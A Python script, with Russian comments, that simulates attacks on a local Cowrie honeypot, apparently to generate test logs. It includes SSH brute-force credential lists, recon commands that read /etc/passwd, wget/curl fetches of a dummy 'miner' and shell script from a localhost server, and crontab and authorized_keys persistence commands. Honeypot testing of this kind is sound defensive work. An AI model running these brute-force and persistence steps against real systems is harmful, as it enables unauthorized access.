#!/usr/bin/env python3
"""Генератор атак на локальный Cowrie (127.0.0.1:2222).

Только localhost. Сценарии: брутфорс, успешный вход после неудач, разведка,
загрузка файлов wget/curl, попытки закрепления (crontab, authorized_keys).
Запуск: python attacks/simulate_attacks.py [--port 2222] [--payload-port 8000]
"""
import argparse
import functools
import http.server
import logging
import tempfile
import threading
import time
from pathlib import Path

import paramiko

logging.getLogger("paramiko").setLevel(logging.CRITICAL)
HOST = "127.0.0.1"


def try_login(port, user, password):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        c.connect(HOST, port=port, username=user, password=password, timeout=10,
                  allow_agent=False, look_for_keys=False, banner_timeout=15, auth_timeout=15)
        return c
    except (paramiko.AuthenticationException, paramiko.SSHException, EOFError, OSError):
        return None


def brute_force(port):
    users = ["admin", "ubnt", "pi", "test", "oracle", "ftpuser"]
    passwords = ["admin", "123456", "password", "12345", "qwerty", "letmein", "root", "toor"]
    n = 0
    for u in users:
        for p in passwords:
            c = try_login(port, u, p)
            n += 1
            if c:
                c.close()
    # дополнительно root с запрещёнными в userdb паролями
    for p in ["root", "123456", "honeypot", "Honeypot1"]:
        c = try_login(port, "root", p)
        n += 1
        if c:
            c.close()
    return n


def run_session(port, user, password, commands, delay=0.6):
    c = try_login(port, user, password)
    if not c:
        return False
    chan = c.invoke_shell()
    time.sleep(1)
    for cmd in commands:
        chan.send(cmd + "\n")
        time.sleep(delay)
        while chan.recv_ready():
            chan.recv(65536)
    chan.close()
    c.close()
    return True


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=2222)
    ap.add_argument("--payload-port", type=int, default=8000)
    a = ap.parse_args()

    d = tempfile.mkdtemp()
    Path(d, "x.sh").write_text("#!/bin/sh\necho test-payload\n")
    Path(d, "miner.tar.gz").write_bytes(b"not-a-real-miner\n" * 10)
    h = functools.partial(http.server.SimpleHTTPRequestHandler, directory=d)
    h.log_message = lambda *args, **kw: None
    srv = http.server.ThreadingHTTPServer((HOST, a.payload_port), h)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    pl = f"http://{HOST}:{a.payload_port}"

    print("brute force attempts:", brute_force(a.port))

    # неудачи, затем успешный вход
    for p in ["admin", "password", "root", "123456"]:
        try_login(a.port, "root", p)
    sessions = [
        ("root", "toor", ["uname -a", "whoami", "id", "cat /etc/passwd", "cat /proc/cpuinfo",
                          "ps aux", "ifconfig", "ls -la /root", "free -m", "w"]),
        ("root", "s3cret", ["uname -a", f"wget {pl}/x.sh -O /tmp/x.sh", "chmod +x /tmp/x.sh",
                            f"curl -O {pl}/miner.tar.gz", "ls -la /tmp"]),
        ("root", "qazwsx", ["whoami", "crontab -l",
                            "echo '* * * * * /tmp/x.sh' >> /etc/crontab",
                            "mkdir -p ~/.ssh",
                            "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ attacker@localhost' >> ~/.ssh/authorized_keys",
                            "chmod 600 ~/.ssh/authorized_keys", "cat ~/.ssh/authorized_keys"]),
        ("tomcat", "tomcat", ["id", "uname -m", "cat /etc/issue", "lscpu", "df -h", "uptime"]),
    ]
    for u, p, cmds in sessions:
        print(u, "session ok:", run_session(a.port, u, p, cmds))
    srv.shutdown()


if __name__ == "__main__":
    main()
